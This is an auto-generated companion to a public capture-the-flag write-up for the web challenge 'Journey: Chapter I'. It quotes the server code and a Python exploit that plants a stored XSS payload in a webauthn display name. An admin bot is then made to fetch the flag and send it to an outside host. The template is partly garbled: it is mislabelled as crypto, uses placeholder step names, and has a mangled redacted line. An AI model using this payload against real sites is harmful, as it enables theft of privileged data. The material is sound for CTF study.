# Journey: Chapter I (web, 278+16 pts, 10 solves)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4D446E60F667BACA`
> Repository: p4-team/ctf
> Original path: 2020-05-10-spam-and-flags-teaser/journey1/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2020-05-10-spam-and-flags-teaser/journey1/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** 2020 05 10 Spam And Flags Teaser
**Difficulty:** 

## Description

Public 2020 05 10 spam and flags teaser write-up for Journey: Chapter I (web, 278+16 pts, 10 solves).

## Concept

Public 2020 05 10 spam and flags teaser write-up for Journey: Chapter I (web, 278+16 pts, 10 solves).

## Objective

Reproduce the documented solution for Journey: Chapter I (web, 278+16 pts, 10 solves) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
Your flag is: 

jsonReq('/get_admin').then(data => { console.log(data); $("#flag").text(data.flag); // ...

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```javascript
app.get('/get_admin', (req, res) => req.session.isAdmin ? res.send({ flag: process.env.FLAG }) : res.send({ err: 'you are not an admin' }))
app.get('/admin_login', (req, res) => { 
    if (crypto.createHash("sha256").update(req.query.pass).digest("hex") === "03d8cdb4ca4edf3f1a1f85d54ebda0bd456b9a7d68029c8fe27ed1cdd7a4e2f3") {
        req.session.isAdmin = true
        res.redirect('/admin.html')
    }
    else
        res.send({ err: 'incorrect password' })
})
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```javascript
app.use(session({ secret: <REDACTED_SECRET> cat', saveUninitialized: true, resave: false, cookie: { maxAge: 48 * 60 * 60 * 1000 /* 48 hours */ } }))
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```javascript
const db = new LevelAdapter('userdb');
const webauthn = new Webauthn({ origin: ORIGIN, store: db, rpName: 'SpamAndFlags CTF 2020 - Journey challenge' })
app.use('/webauthn', webauthn.initialize())
// ...
app.get('/favorites', async function (req, res) {
    const { favId, type } = req.query
    const obj = await db.get(`fav_${favId}`)
    if (obj && type in obj)
        res.send(obj[type])
    else
        res.send({ err: 'not found' })
});
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** const user = {
  id: base64url(crypto.randomBytes(32)),
  [usernameField]: username,
}

Object.entries(this.config.userFields).forEach(([bodyKey, dbKey]) => {
  user[dbKey] = req.body[bodyKey]
})

await this.store.put(username, user)

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```python
from random import randint
import requests as rq

URL = "http://journey.ctf.spamandhex.com"
ID = 'pwnujemy' + str(randint(0, 10**9))

payload = 'fetch("/get_admin", {method:"GET",credentials:"include"}).then(response => response.text()).then(flag => window.location="https://jakub.kadziolka.net/1337/cat.jpg?"+flag);'

challenge = rq.post(URL+"/webauthn/register",
    json={
        'name': 'fav_' + ID,
        'displayName': payload
    }).json()

report = rq.get(URL+"/report",
    params={
        'url': URL+"/favorites?type=displayName&favId="+ID,
    })
```

## Source

- Repository: `p4-team/ctf`
- Path: `2020-05-10-spam-and-flags-teaser/journey1/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2020-05-10-spam-and-flags-teaser/journey1/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
